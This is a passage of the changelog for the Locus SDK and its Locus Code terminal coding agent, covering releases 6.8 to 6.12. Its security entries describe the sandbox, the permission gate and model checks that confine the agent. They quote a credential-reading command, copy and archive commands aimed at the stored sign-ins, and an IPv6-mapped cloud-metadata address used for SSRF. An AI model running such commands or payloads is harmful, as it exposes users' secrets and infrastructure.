  keeps the read: `find . -name '*.py'`.
- **Locus Code: text typed into a background command is weighed like a command
  line:** the never-run list and the `Bash(...)` rules hold for it.
- **Locus Code: files that decide what runs later are asked about each time.**
  A change through a file tool to anything in a `.git` folder, a
  `.locus/settings.json`, or the hooks folder asks in the default,
  accept-edits and auto modes.
- **Locus Code: more tools go through the gate:** `task`, `remember`,
  `wait_shell` and `skill_file`. `Read(...)` rules hold for the file
  `zoom_image` or `lsp` is pointed at, and both read inside the project only.
- **Locus Code: "Don't ask again" offers the exact line for a program that
  runs anything,** such as `uv run` or `npm exec` with no tool named.
- **Locus Code: a scheduled prompt runs no command the engine answers
  itself,** and a session that moves into a worktree keeps its settings and
  takes only deny and ask rules from the new folder.
- **Locus Code: `web_fetch` follows a redirect only on the site the gate
  weighed.** The answer names where another site's redirect leads.
- **Locus Code: helper programs are started by a full path found outside the
  project:** git, node, ripgrep, npm, pipx, the OCI CLI, ImageMagick and
  language servers. One found only inside the project is reported and not
  started. Every launcher starts Python with `-P`.
- **Locus Code: before a folder is trusted, less of it is read.** Example
  prompts come from the branch name only, a project's command, subagent type
  or skill takes no name already in use, and an instruction file that links
  out of the project is not read.
- **Locus Code: the key variable of every provider that can be connected is
  withheld** from the agent's commands and from language servers, and scrubbed
  from output.
- **Locus Code: `zoom_image` hands a picture program only what its content
  says is a PNG, JPEG, GIF or WebP.**
- **Locus Code: the installers fetch from `https` addresses only** when they
  fall back from curl, asking for each address by itself.
- **Locus Code: the command sandbox closes more.** Many more places a tool
  keeps a sign-in are unreadable inside it, and the settings page lists them.
  On macOS a confined command writes no terminal but its own, changes no
  preference, and starts neither `ps` nor `top`. In a git folder only git's
  own store is written. On Linux the sandbox starts `bwrap` by a full path
  that a command cannot write, and hides the folder of system services as a
  whole. A temp folder there with more than a few hundred places to hide is
  given to the command empty, with the project and the `allowWrite` folders
  in it. No folder is made or removed under `.locus/worktrees` from inside,
  and a `gitdir` file that appears in a git folder during a command is
  removed when it ends. The sandbox's proxy writes the `Host` header from
  the address it checked.
- **The release workflow publishes only from a release or a version tag,**
  after the import check. CI unpacks its secret scanner against a checksum,
  pins the scanner and the build backend to one version, names service images
  by digest, and judges a pull request by the base branch's copy of the script
  that decides which checks run.
- **The lock takes an `e2b` release that no longer depends on `wcmatch`.**

## [6.12.0] - 2026-12-23

### Added

- **`locus upgrade`, and a line when a newer release is out.** The
  `locus` command looks up the latest `locus-sdk` release on GitHub at most
  once a day, in a process of its own so that no command waits for it, and
  says on standard error when a newer one is out. `locus upgrade` installs
  it into the Python that runs the command (`--check` only reports,
  `--version` picks one). Locus Code does the same for itself, and upgrades
  the way it was installed. Off in CI, outside a terminal, and with
  `LOCUS_NO_UPDATE_CHECK=1`.

- **`/mcp` in Locus Code.** `/mcp` lists the MCP servers of a session and
  where each one stands. `/mcp add` asks for a name and then for a command
  line or an address, tries the server and stores it, and its tools join
  the session at once. A server that asks for a sign-in is signed in to in
  the browser (OAuth 2.1, with the answer coming back to this machine),
  with a token or with a header. `/mcp login`, `/mcp logout`, `/mcp tools`,
  `/mcp reconnect` and `/mcp remove` do the rest. A settings file is written
  whole and keeps its mode. A project's settings file is never written
  through a link, and your own is, with the file it leads to named.
- **A sign-in to an MCP server is kept apart, and no session opens a
  browser on its own.** `"oauth": true` in a server's entry marks a server
  signed in to in the browser. What the sign-in returns is kept under
  `mcp-tokens` in the Locus Code home, readable by you alone, refused to
  the agent's file tools and closed to its commands in the sandbox. A
  server with no usable sign-in is reported with the command that signs
  in, at the start of a session and with `-p`.
  Esc stops the wait for the browser and keeps nothing half-made.
  An address whose first answer is lost on the way, as can happen on
  Windows with a server that answers and closes at once, is asked again.
- **What you type for an MCP server is never written into a settings
  file.** A token, the value of a header and the value of a variable a
  program needs are kept under `mcp-tokens` as well, one file a server,
  and the server's entry names them under `kept`. They belong to the
  address or the command they were typed for, `/mcp logout` and
  `/mcp remove` forget them, and a file that cannot be closed to the
  other accounts of the machine is not written. A server's name written
  into a settings file by hand never becomes part of a path: one that no
  file can be named after is reported, with what to rename it to.
- **The Locus Code pages say which API an OCI model is reached on.** The
  models page lists the three APIs of OCI Generative AI, which models go
  to which and what stays the same on all three; the page on connecting a
  model points to it.
- **The Locus Code guides and reference have a page for each subject.**
  The sandbox, automatic mode, the audit log, sessions, worktrees, goals,
  going back and the other subjects that were sections of a long page are
  pages of their own, in six groups of guides. The reference gains
  keyboard shortcuts, environment variables, permission rules, a hooks
  reference, output formats, files and folders, a glossary and release
  notes. New pages say how Locus Code works, how to get good results from
  it, and how its security layers fit together.

### Changed

- **Locus Code names the models on Oracle's list.** A session signed in to
  OCI Generative AI starts on `oci:openai.gpt-oss-120b`. The sign-in and
  the `/model` menu offer `openai.gpt-oss-120b`, `google.gemini-2.5-pro`,
  `xai.grok-4.7` and `meta.llama-4-maverick-17b-128e-instruct-fp8`, all of
  them on the
  [list of pretrained models](https://docs.oracle.com/en-us/iaas/Content/generative-ai/pretrained-models.htm).
  Any other model id the account reaches can still be typed, and a model
  named in the settings is kept.
- **The gpt-oss models edit with the replace tools in Locus Code.** Offered
  the patch tool as well, `openai.gpt-oss-120b` got its first edit calls
  wrong in every run tried. A gpt-oss model is now given `edit`,
  `multi_edit` and `write`, as other open-weight models are.
- **The checks of a Locus Code session on OCI Generative AI are read by
  Llama models.** The second look in automatic mode asks
  `meta.llama-3.3-70b-instruct`, then
  `meta.llama-4-maverick-17b-128e-instruct-fp8`, which also reads the
  answer check. `autoMode.model` and `answerCheck.model` name another.
- **Web search in a Locus Code session on OCI Generative AI needs a model
  named for it.** No model is assumed to search there.
  `"webSearch": {"model": "provider:model"}` names one, at any provider you
  are signed in to.

### Fixed

- **A sign-in in Locus Code is used when the key in the shell is refused.**
  With a provider's key variable set to a key that the provider no longer
  accepts, `/login` answered "Connected" and the next message still went
  out with the variable's key and failed with a 401. A sign-in now tries the
  key in the environment once. When the provider refuses it, the stored key
  is used and the sign-in says so, until the variable holds another key.
  Only a short fingerprint of the refused key is kept, never the key.
  `locus logout` no longer says that a key in the environment "still
  works", which nothing had tried. The notice that the check on automatic
  mode is off now says when the provider refused the sign-in, and no longer
  says "in time" of a model that failed and was not slow.
- **A gpt-oss model's first read of a file succeeds in Locus Code.** A
  gpt-oss model asks the `read` tool for `line_start` to `line_end`,
  numbered from one, and the call failed until the model tried the tool's
  own `offset` and `limit`: once in every session. The two names are now
  accepted and read as that range. The tool's schema is unchanged, and
  `offset` and `limit` win when a call carries both.
- **The time beside a finished command in Locus Code is the time it ran.**
  A call that waited for your answer showed the wait as part of its time:
  a test run of a hundredth of a second read `exit 0 · 17.6s`. The wait for
  an answer, and for the second look in automatic mode, is no longer
  counted.
- **A command that names the stored sign-ins of Locus Code asks first.**
  Without the sandbox, a read-only command such as
  `cat ~/.locus/credentials.json` ran without a question, in every mode. A
  command line that names the file of provider sign-ins or the `mcp-tokens`
  folder is now asked for every time, and no rule, hook or mode answers for
  you. That covers the name written from `~` or a variable, a pattern or
  braces that cover it, a link that leads there, a `cd` into the folder,
  and a search of a folder that holds them. A copy or an archive of such a
  folder asks as well (`cp -r`, `rsync`, `tar`, `zip`, and in PowerShell
  `Copy-Item` and `Compress-Archive`), and so does the name in the text a
  `<<<` hands a command. A copy into such a folder does not. With the
  sandbox on nothing is asked, since a command cannot read them there.
- **The file tools of Locus Code keep the stored sign-ins out in two more
  cases.** A search of a folder that holds them leaves their lines out,
  which matters in a session started in your home folder. On a volume that
  sets capitals aside, the file is refused under other capitals as well.
- **A sign-in to an MCP server is replaced in what a tool returns**, where
  its exact text turns up, before the model or the transcript sees it, as a
  model provider key already was.
- **`locus -p` prints what a command of Locus Code reports.**
  `locus -p "/mcp list"`, `locus -p "/skills"` and the other commands that
  only report printed nothing. Their answer is now printed, and the `result`
  of `--output-format json` carries it.

## [6.11.2] - 2026-12-22

### Added

- **`locus` alone starts Locus Code, where it is installed.** Locus Code, the
  coding agent for the terminal built on the SDK (`locus-code/`), answers to
  the same `locus` command. A line that starts with one of the SDK's
  subcommands (`locus run`, `locus serve`, `locus eval`, ...) is the SDK's, as
  before. Every other line (no argument, an option, a prompt) starts Locus
  Code. Without Locus Code installed, nothing changes. Locus Code is found
  in the same Python environment, or as the `locus-code` command on the
  `PATH`: its own installers keep it apart, so in a project's environment
  that has the SDK, `locus` still starts it.
- **Every install of Locus Code has a `locus-code` command.** The one-line
  installers, the installer download and the npm package now write it beside
  `locus`, as the wheel did: the same program under a name that is only its
  own. It is what the SDK's `locus` starts Locus Code through, and what to
  type in an environment whose `locus-sdk` is from before that. A
  `locus-code` an installer did not write is left alone, and uninstalling
  removes both commands.
- **Locus Code has a site of its own.** Its pages (`docs/code/`) are built
  apart from the SDK's (`mkdocs.code.yml`) and published in the `code/`
  folder of the SDK's site, with the same addresses as before. The site has
  a landing page, a menu of its own (Get started, Guides, Reference), its
  own search, and a tab that leads back to the SDK. An overview page lists
  every page, group by group.
- **The SDK's site leads to Locus Code.** The menu ends with a Locus Code
  tab, a line over the home page's headline announces it, and a "Two ways to
  build" block puts the SDK and Locus Code side by side: write the agents,
  or describe the workflow. The full product name over the headline shows
  where the header does not carry it.
- **Links between the two sites are written as paths.** A page of one site
  links a page of the other by the path of its file; the build turns it into
  the page's address and stops on a path that names no page
  (`hooks/sister_site.py`). `LOCUS_SDK_SITE` and `LOCUS_CODE_SITE` move the
  two addresses for a preview.
- **A page takes each way to connect a model step by step.** "Connect a
  model" on the Locus Code site goes through Oracle Cloud (OCI Generative
  AI), Anthropic, OpenAI, the other hosted providers, a model server on the
  machine and a gateway: what you need, each question of the sign-in, the
  environment variables that do the same in a pipeline, how to check, switch
  and sign out, and what each refusal means.
- **The Locus Code pages cover what the program does.** New on the pages:
  the commands that never run, the grammar of permission rules, the fields
  of the audit log, where the file tools reach, the OCI sign-in step by
  step, every provider `locus login` takes by name, every key, prompt
  history, your own `!` commands, long conversations, the result object and
  the events of `locus -p`, what an editor is told to start, what a turn
  that stopped by itself means, what a Linux machine needs besides, every
  file Locus Code keeps, and what leaves the machine. Tests hold the
  provider names, the keys, the result object, the events and the stop
  notices to the source.
- **Locus Code looks its own pages up.** `locus_docs` reads the index of the
  Locus Code site next to the SDK's, so a question about a setting or a
  command of Locus Code is answered from its documentation. A mirror that
  carries the SDK's site alone works as before.
- **Locus Code builds agents that call a real model.** Asked for an agent,
  a team or a workflow, it uses the model the project is set up for or the
  one you name. The SDK's scripted test models stay in tests: they are not
  put in the program you asked for, and an answer the agent is meant to reach
  is not written into the code. Where no model can be reached, it says so.
- **The Locus Code landing page shows a session that builds a team.** One
  request, the file Locus Code wrote on the SDK and its run, as a picture
  that moves by itself; where the system asks for reduced motion it is a
  still. "Building agents on the SDK" carries the request and the file.
- **Locus Code installs through npm and pipx by one line each.** Next to the
  one-command installer, the pages give an `npm install -g` and a
  `pipx install` line that name the release's files by their address.
- **A Locus Code logo.** The Locus mark and wordmark with "code" as the name
  of the product, as a still and as an animation that plays once
  (`docs/img/locus-code-logo*.svg`).
- **`/skills`, and a skill run by its name, in Locus Code.** `/skills` lists
  the skills of the session, where each one comes from (built-in, yours, the
  project's) and any skill folder that did not load, with the reason.
  `/<skill name> [request]` sends the agent to load that skill first and
  apply it to the request, and the skills are in the `/` menu under their
  own names. A skill written by hand is offered from the next message on,
  and a folder that does not load is reported when the session starts.
- **Locus Code signs in to a Dedicated AI Cluster.** `locus login dedicated`,
  the second row of the sign-in menu and `/login dedicated` connect the
  endpoints of a Dedicated AI Cluster of OCI Generative AI with the Oracle
  Cloud profile the shared models use. The endpoints the profile can see are
  listed with the model each serves, so an OCID is pasted only for one that
  is not listed: its region is read from the OCID and its compartment from
  the endpoint. A model is written `oci-dedicated:<endpoint>`. On an endpoint
  no effort level and no picture is sent, no cost is shown, and the check on
  automatic mode and the check of the answer are asked of the session's own
  model. The OCI Generative AI row of the menu no longer names model
  families.
- **Locus Code runs on Windows.** One command in PowerShell installs it on
  Windows 10 and 11:
  `irm https://raw.githubusercontent.com/oracle/locus/main/locus-code/install.ps1 | iex`.
  The download brings its own Python and Node.js, is checked against the
  release's checksums and needs no administrator. `locus` starts from
  PowerShell, Windows PowerShell 5.1, the Command Prompt and Windows
  Terminal; the interface, the sign-in dialogs and the first run are drawn
  in a Windows console as they are in a terminal elsewhere. A release
  carries a `windows-x64` download beside the ones for macOS and Linux.
- **Locus Code: on Windows the agent's commands run in Git Bash, or in
  PowerShell where there is no Git for Windows.** A Windows machine with
  nothing added still runs commands. `"shell"` in the settings and
  `LOCUS_CODE_SHELL` choose `bash` or `powershell` on any system, and
  `/status` names the shell. In PowerShell the permission check reads a
  command in PowerShell's own language: a command that only reads runs
  without a question, a rule written for `rm` covers `Remove-Item`, `del`
  and `ri`, the never-run list has PowerShell's entries, and a line the
  check cannot follow is asked about as a whole. PowerShell 7 is used where
  it is installed, Windows PowerShell 5.1 otherwise.
- **Locus Code on Windows keeps what it keeps elsewhere.** The sign-ins file
  is closed to other accounts by an access list. The administrator's
  settings are read from `Program Files`, where only an administrator
  writes. A file name that Windows opens as something else (a stream name, a
  trailing dot or space, a device name) is refused by the file tools. A
  command that is stopped ends with everything it started. There is no
  sandbox for shell commands on Windows.
- **Reference pages for Locus Code.** The Locus Code tab gains a page for
  each thing a person extends or looks up: skills, subagents, hooks, MCP
  servers, instructions and memory, common tasks, the `locus` command line,
  every `/` command, every key of `settings.json` with every environment
  variable, every tool with what the permission gate counts it as, and
  troubleshooting. The sidebars group them as Get started, Work with it,
  Extend it, Stay in control, Automate and Reference.
- **Tests that keep Locus Code's commands tested and documented.** One test
  fails when a `/` command, a command of `locus` or one of its options has
  no test; others fail when a command, an option, a settings key, an
  environment variable, a hook event or a tool is missing from its
  reference page. A new CI job runs the engine's lint, type check and
  tests, which no job ran before.

### Changed

- **`locus login` asks the way the Locus Code interface asks.** In a terminal
  each question of the sign-in, and of the first run, is the question dialog
  of the interface: a box, the choices under a pointer, the arrow keys,
  Enter to choose and Esc to leave. A key is drawn as dots and counted. A
  dialog is taken away once answered, the answers stay one line each, a line
  turns while a key is tried or the browser sign-in is waited for, and the
  ending says what was connected and where it is stored. `locus logout`
  with several stored sign-ins asks which one. A terminal that cannot draw
  a dialog, and a script, get what they got before.
- **The Locus Code installer shows a folder under your home as `~`.** It
  prints `Installed: ~/.local/bin/locus`, not the full path.
- **A Locus Code page names the product in its browser title and link
  preview**, as in "Hooks · Locus Code", which keeps it apart from the SDK
  page of the same name in a search result. The Locus Code landing page is
  described to search engines as an application (`SoftwareApplication`).
- **The first run of Locus Code lets you step back.** Leaving a question of
  a sign-in (Esc in a dialog, an empty line where there is none) returns to
  the list of providers, where it used to end the first run. Its sentences
  fold between words at the terminal's edge.
- **Locus Code has a pipeline of its own.** A change to `locus-code/` is
  checked by the `Locus Code` workflow: the client, the engine and the
  downloads. The SDK's workflow no longer builds Locus Code, and its unit
  matrix, integration tests, notebooks and image do not run for a pull
  request that changes only Locus Code, its pages or the changelog. A
  release of Locus Code checks the tagged commit, and the tag against the
  version in the tree, before it attaches anything.

### Fixed

- **Locus Code starts on a machine without git.** A session ended with
  `git was not found on PATH` before it opened. The folder it is started in
  is now taken as the project.
- **Locus Code on Windows: the interface is not started on a Node.js that
  loses keys.** In a Windows console, Node.js before 22.17 hands Shift+Tab
  over as Tab and drops a paste. The launcher names the versions that work,
  and `locus doctor` marks the line. The download's own Node.js is not
  affected.
- **Locus Code says when a hook fails or refuses.** A hook that ended with an
  error, or that blocked a call, was meant to show a warning and showed
  nothing: the message was started from the thread the hook ran on, and
  lost. The warning now reaches the person, and a failure names the exit
  code with what the hook printed.
- **Three wordings of the Locus Code command line.** `locus acp --help`
  shows its usage as `locus acp`; `locus code eval` says `1 tool call`, not
  `1 tool calls`; and the help of `--debug` says that with `-p` the log goes
  to standard error.
- **Locus Code: an endpoint of your own that speaks the Anthropic API, given
  with `/v1` at its end, now answers.** The sign-in accepted the address and
  every turn then failed with a 404 on `/v1/v1/messages`.
- **Locus Code: the name proposed for such an endpoint is one the sign-in
  accepts.** It proposed the provider's own name and then refused it.
- **Locus Code: a rejected key is not repeated in a failed turn's message.**
  A provider's own echo of the key, first and last characters, reached the
  notice and the transcript.

## [6.11.1] - 2026-12-18

### Added

- **The Codex skill installs as a Codex plugin.** The repository is a plugin
  marketplace: `codex plugin marketplace add oracle/locus`, then
  `codex plugin add locus-sdk@oracle-locus`, gives Codex the skill in every
  project on the machine without placing it in each. It needs Codex CLI
  0.142.0 or later, and a task names the skill with `$locus-sdk:locus`; the
  Codex guide covers checking, using, updating and removing the plugin, and
  what to do when an install fails. `.agents/plugin.json`
  is the manifest; it states the SDK's version, and the release check now
  compares the two. `scripts/build_codex_plugin.py` checks the package
  against the rules a public plugin directory publishes and writes the ZIP
  such a directory takes.

## [6.11.0] - 2026-12-17

### Added

- **A hook can hold a tool call for a person.** In `on_before_tool_call`,
  `event.interrupt = "Refund 49.00 on ord-1?"` holds the call: it does not
  run, the calls after it in the turn wait, and the run pauses on an
  `InterruptEvent` with the options `approve` and `deny`.
  `agent.resume("approve")` performs the call, with hooks seeing
  `event.approved`; any other response declines it and the model reads why.
  The answer is read by the runtime, so it holds in a later process that
  resumes the thread from a checkpoint. A hook that sets `event.cancel`
  outranks the hold, and code mode refuses a held call.
- **`GuardrailError`.** `GuardrailsHook` and `ContentFilterHook` raise it
  when they block a prompt, a tool or its arguments. It is a `LocusError`
  with `rule`, `location` and `tool_name`, and also a `ValueError`, which is
  what both hooks raised before, so existing handlers keep working.
- **`schemes=` on `validate_url` and `is_safe_url`**, for a caller that
  dispatches a scheme other than `http` and `https`.
- **A Codex scenario for the approval pause**, `codex/scenarios/26-approval-pause`.

### Changed

- **`SteeringHook` pauses the run on INTERRUPT.** The judge's INTERRUPT
  answer, and every tool in `interrupt_tools`, now holds the call for a
  person as described above. Before, the call was skipped, the model was
  told it `REQUIRES APPROVAL`, and the run carried on with nobody asked.
  `SteeringHook(on_interrupt="cancel")` keeps that behaviour for a run
  nobody is watching.
- **A paused run says so.** `run_sync`, `arun` and the server's `/invoke`
  return `stop_reason == "interrupted"` with the question as the message
  when the run pauses for a person, for `ask_user`, a gated tool and a hook
  alike. Before, a pause was reported as `complete` with an empty message.
- **The `mcp` extra installs `fastmcp`.** `pip install "locus-sdk[mcp]"` now
  brings what `LocusMCPServer`, `create_tool_server` and `locus mcp serve`
  need, as well as the client. The `sdk` extra gains it too.

### Fixed

- **A guardrail block names the rule that blocked.** With one rule set to
  warn and another blocking, the error message described the first
  violation seen, which could be the warning.
- **The notebooks' mock model calls the tool the prompt asks for.** It
  prefers a tool whose name shares a word with the prompt, and it compared
  whole names, so `get_weather` never met "weather" and an offline run
  called the first bound tool. Names now split on underscores. Notebook 06's
  console part and notebook 40's second prompt call the tool written for
  the request, and notebook 68 asks for its restart in plain words.

### Security

- **`validate_url` and `is_safe_url` refuse every scheme but `http` and
  `https`.** `file://`, `ftp://`, `gopher://` and the rest passed whenever
  their host resolved to a public address.
- **The cloud-metadata block holds for IPv4-mapped IPv6 addresses.**
  `http://[::ffff:169.254.169.254]/` passed with `allow_private=True`,
  although metadata addresses are documented as blocked regardless of that
  opt-in. A mapped address is now judged as the IPv4 address it reaches.

## [6.10.0] - 2026-12-17

### Added

- **Thirteen more Codex scenarios.** `codex/scenarios/13` to `25` each give
  Codex a task in an empty directory and a check that runs in the project it
  built: a policy file with `locus policy lint`, the tool-call judge, an
  evaluation suite with a CI gate, two OCI tenancies, an A2A peer, resumable
  server runs, a pipeline with a handoff, an MCP tool server, a
  `locus deploy` dry run, a signed audit export, model fallback, context
  compaction and guardrails. `python codex/scenarios/run.py` runs the whole
  series.
- **The capabilities page covers the whole SDK.** New sections for OCI
  tenancies, the coding harness and its sandbox backends, and the command
  line and deployment, and rows for the pages it did not link: DeepAgent,
  state, prompts, errors, typed decisions, the test doubles, the policy file,
  the tool-call judge, the cognitive router, the OCI Responses API, Dedicated
  AI Clusters, the long-term memory manager, `PgCheckpointer` and
  `locus eval`. `tests/docs/test_capabilities_page.py` requires every concept
  page and how-to guide in the navigation to be linked from it.

### Changed

- **The Codex skill covers the whole SDK.** `.agents/skills/locus/` (what
  `locus codex init` places) now teaches OCI tenancies, every `locus`
  command with its actions, every install extra, every provider prefix and
  every `Agent` option. Its references gain durable runs and crash replay,
  tiered compaction, resilience and fallback, the sandbox backends and
  `locus deploy`, MCP sign-in and serving, the built-in guardrail, steering
  and telemetry hooks, `locus eval trend`, typed grounding, playbooks v2 and
  the URL and path guards. `tests/docs/test_codex_skill.py` measures the
  skill against the installed SDK: every sub-package, command, extra, prefix
  and `Agent` option has to be named.
- **The Codex page quotes the scenario list and the skill's reference index**
  from `codex/scenarios/README.md` and the skill itself, so the page cannot
  fall behind either.

### Fixed

- **The Codex-on-OCI gateway installs `a2a-sdk`.** The LiteLLM proxy imports
  it at start-up and stopped with a `TypeError` without it; the install line
  in `examples/codex-on-oci/`, `codex/README.md` and the Codex page is now
  `pip install "litellm[proxy]" a2a-sdk oci`.
- **Install hints name the package.** The messages raised when a checkpoint
  backend's driver or OpenTelemetry is missing said `pip install
  locus[...]`; they now say `pip install 'locus-sdk[...]'`. The hint raised
  when an OpenAI-compatible provider has no endpoint showed
  `Agent(model=..., base_url=...)`, a keyword `Agent` refuses, and now shows
  the `get_model(..., base_url=...)` call that works.
- **Documentation that disagreed with the code.**
  - A `GuardrailsHook` refusal ends the run with `ValueError`; the
    guardrails page now says so and shows how to catch it.
  - `SteeringHook`'s `INTERRUPT` cancels the call and tells the model; it
    does not pause the run. The guardrails and hooks pages said it paused
    for a person.
  - `ContentFilterHook` checks the prompt and tool arguments;
    `OutputFilterHook` is the output filter.
  - `locus eval run` stores a report only with `--store`;
    `LOCUS_EVAL_STORE` is read by `locus eval trend` and `report_store()`.
  - The environment-variables page separates what the notebook harness
    reads from what the SDK reads on its own, and the OSV check is listed
    for `pnpx`, the launcher it recognises.
  - The `oci:` factory reads `LOCUS_OCI_PROFILE`, then `OCI_PROFILE`, for
    every transport, and the endpoint resolution order of the
    OpenAI-compatible providers lists `RUNPOD_BASE_URL`, `GEMINI_BASE_URL`
    and `RUNPOD_ENDPOINT_ID`.
  - Smaller corrections: `await agent.arun(...)` in the RAG example,
    `default_tiers(native=True)` as a function of `locus.memory.tiers`, the
    scope of `@tool(idempotent=True)` on the tools page, the default span
    name on the MCP page, and the `RequiredProbe` and `@hook` docstrings.
- `AGENTS.md` and the `Makefile` no longer name a `packages/` directory the
  repository does not have.

## [6.9.0] - 2026-12-10

### Added

- **`locus.tenancy`: an OCI tenancy as a first-class object.** `Tenancy` names
  one tenancy and how to authenticate to it (`ProfileAuth`, `ApiKeyAuth`,
  `InstancePrincipalAuth`, `ResourcePrincipalAuth`), and `TenancyRegistry`
  holds the tenancies a process may work in, built in code or read from a
  TOML file that references secrets and never holds them. Region, compartment
  and credentials resolve from the tenancy and never from the process
  environment, so several tenancies can live in one process; an unknown name
  is refused. `tenancy.model(...)` builds a Generative AI model of the tenancy
  and `tenancy.client(...)` any OCI SDK client signed for it.
  This is the account boundary, not the application-level tenant of
  `PgCheckpointer(tenant=)`.
- **`across_tenancies()` runs the same work once per tenancy, and a resource
  of one tenancy refuses to run in another.** The work runs with its tenancy
  active, in parallel or one after another, and each tenancy returns a
  `TenancyResult` (`ok`, `failed` or `skipped`), so one tenancy's failure
  never stops the others. A model or embedder built by `tenancy.model()` or
  `tenancy.embedder()` is bound to its tenancy: called while another tenancy
  is active it raises `TenancyMismatchError` before any request is made.
  `current_tenancy()` names the tenancy the work runs in. New concept page
  [Multi-tenancy on OCI](docs/concepts/tenancy.md) and API reference.
- **`A2AServer(public_card=True)` serves the Agent Card without the bearer
  token**, at `/.well-known/agent-card.json` and the `/agent-card` alias, so a
  peer that reads the card before it authenticates, as the A2A Python SDK's
  `create_client(url)` does, discovers the `bearerAuth` scheme instead of
  getting a 401. Every other route, `/extendedAgentCard` included, still
  requires the token. The default is unchanged: with `api_key` set, the card
  is behind the token too.

## [6.8.6] - 2026-12-07

### Added

- **Two things a model can tell, or learn from, the loop**, for a model that
  is a call into a host with its own rules, such as a Temporal Activity.
  `handles_retries = True` on a model class says the host already retries
  each call: the loop then makes one attempt per call and `model_retry` does
  not apply, so a failure the host declared final is not started again (with
  `ModelRetryConfig(retry_unclassified=True)` it was).
  `locus.agent.answer_tokens_held()` is `True` inside `model.stream()` when
  the agent runs with a `final_answer_verifier` and
  `hold_final_answer_tokens`, so a model that also shows its chunks to someone
  itself can keep a draft the loop would drop out of sight.

## [6.8.5] - 2026-12-07

### Added

- **OpenRouter app attribution.** `openrouter:` models send
  `HTTP-Referer: https://locusagents.ai` and `X-OpenRouter-Title: Locus`, so
  OpenRouter credits the usage to Locus in its public rankings. Passing your
  own `HTTP-Referer` or `X-OpenRouter-Title` in `default_headers` replaces both,
  to credit your app; `LOCUS_APP_ATTRIBUTION=0` sends none. Other providers
  are unchanged.

## [6.8.4] - 2026-12-07

No changes to the SDK's code. This release refreshes the package page on
PyPI, which is built from the README and the project links at release time.

### Changed

- **The PyPI page links to the documentation site.** Homepage now points to
  [locusagents.ai](https://locusagents.ai/), and Changelog, Examples and
  Discussions sit beside Documentation, Repository and Issues.
- **The README starts with something to run.** `pip install locus-sdk &&
  python -m locus.rogue` runs offline with no account and shows the admission
  gate stop a compromised model. A "What are you building?" table links the
  eight use-case guides.

### Added

- **Use-case guides** at [locusagents.ai/use-cases](https://locusagents.ai/use-cases/):
  human-in-the-loop agents, local models, RAG on Oracle Database 26ai, MCP
  tools, a sandbox for coding agents, guardrails, OpenTelemetry observability
  and durable agents, each with a diagram.
- **A dev container** for GitHub Codespaces and VS Code, with the examples set
  to run on the mock model.
- **Issue templates** for bug reports and feature requests.

## [6.8.3] - 2026-11-30

### Fixed

- **A question beside other calls is asked once and answered where it was
  asked.** Under the concurrent executor, a call still running when a sibling
  paused the turn with anything but an approval hold (`ask_user`, a tool that
  returns the interrupt marker) was cancelled part way. `resume` then recorded
  the person's answer as that call's result, ran the pausing tool a second
  time, and paused again (#663). Now:
  - a paused turn names the call it waits on (`_locus_paused_call` in the
    state), and `resume` answers that call, whatever its place in the turn
    and whatever it is called;
  - under the concurrent executor every pause lets the calls already running
    beside it finish, as an approval hold has since 6.8.2, and the turn pauses
    with their results.

### Changed

- **A pause no longer cancels the calls running beside it** under
  `tool_execution="concurrent"`. They used to be cancelled so that a call's
  effects did not land after a question; a cancelled call had often started
  its work already, and what it had done was lost or done twice. A turn that
  must not run a call before a question is answered uses
  `tool_execution="sequential"`, where the calls after the pausing one wait
  for the resume.

## [6.8.2] - 2026-11-30

### Fixed

- **A turn of several tool calls with one held comes back whole.** A model
  turn that made three calls, the second held for approval, paused with the
  other two calls' results nowhere: the loop returned at the held call and
  dropped what its siblings had returned. `resume(..., perform_dangling=True)`
  then performed the first call without a result, which was not the held one:
  a call that had already run ran again, the approved call was never
  performed, and the model was asked with one result for three calls. Now:
  - the turn pauses with the results of the calls that finished, in the
    checkpoint;
  - `resume` performs the call the hold names, then runs the calls of that
    turn the pause cut short, in the turn's order, so the model is asked with
    a result for every call it made;
  - a second call of the turn that needs a person pauses the thread again, on
    it, with everything before it kept (`resume` yields the `InterruptEvent`);
  - under the concurrent executor, a call held for approval no longer cancels
    the siblings already running beside it: a sibling cancelled mid-flight
    may have done its work with nothing to show for it. `ask_user` still
    stops the batch, and so does a hold under the sequential executor, where
    the calls after it have not started. A sibling that had finished when the
    batch stopped keeps its result (`ToolContextFactory.undelivered`).

## [6.8.1] - 2026-11-26

### Fixed

- **Parallel tool calls on one stream index are no longer joined into one.** A
  streamed delta names its call by `index`, and `OpenAIModel.stream`
  accumulated by index alone. Some OpenAI-compatible servers give every
  parallel call index 0; the calls then came out as one `ToolCall` with the
  last call's name and id and every call's arguments end to end
  (`{"path": "repo"}{"pattern": "**/*", "path": "repo"}`), which is not JSON,
  so `malformed_arguments` was set and nothing ran. A delta that carries a
  different call id on an index already in use now starts a new call.

## [6.8.0] - 2026-11-26

### Added

- **`get_model("oci:<model>", transport="responses")`** builds an
  `OCIResponsesModel`, with the same environment defaults as the other
  transports. The Responses transport stays opt-in.

- **A seam for the loop's clock, ids and randomness.** The agent loop and the
  multi-agent shapes read `time`, `datetime.now`, `uuid4` and `random`
  directly, so a host that replays them, such as a Temporal workflow, could
  not make a replayed run read the values the first run read. `locus.core`,
  `locus.agent`, `locus.multiagent` and the tool executor now read them
  through `locus.core.sources` (`now`, `time`, `monotonic`, `uuid4`,
  `uniform`), and `sources.set_sources(...)` installs a host's own
  `RuntimeSources`. Nothing changes without that call: `SystemSources` is the
  system clock and random ids. Durations in these modules are all measured on
  one clock, `sources.monotonic()`. A unit test fails when one of these
  modules reads the clock, an id or a random number directly.

### Fixed

- **`get_model("oci:cohere.…")` reads the profile and region from the
  environment.** The V1 transport took its profile from `OCI_PROFILE` and its
  region from `OCI_REGION`; Cohere models and Dedicated AI Cluster endpoints,
  which go through `OCIModel`, ignored both. With no `DEFAULT` profile the
  model failed on its first call with the OCI SDK's "config missing" error,
  and with a profile whose home region does not serve the model on demand it
  failed with `404 Entity with key cohere.… not found`. Every transport now
  takes `LOCUS_OCI_PROFILE` / `OCI_PROFILE` and `LOCUS_OCI_REGION` /
  `OCI_REGION` when the caller names neither. Explicit arguments win, and
  with nothing set `OCIModel` keeps the `DEFAULT` profile and its region.
- **A model that takes function tools only on the Responses API says so.**
  The chat endpoint refuses tools under reasoning, and Locus sends the request
  again with `reasoning_effort="none"`. `openai.gpt-6.2-sol` refuses `none`
  too, so the run ended with the endpoint's second 400, "'reasoning_effort'
  does not support 'none' with this model". Both chat transports now raise
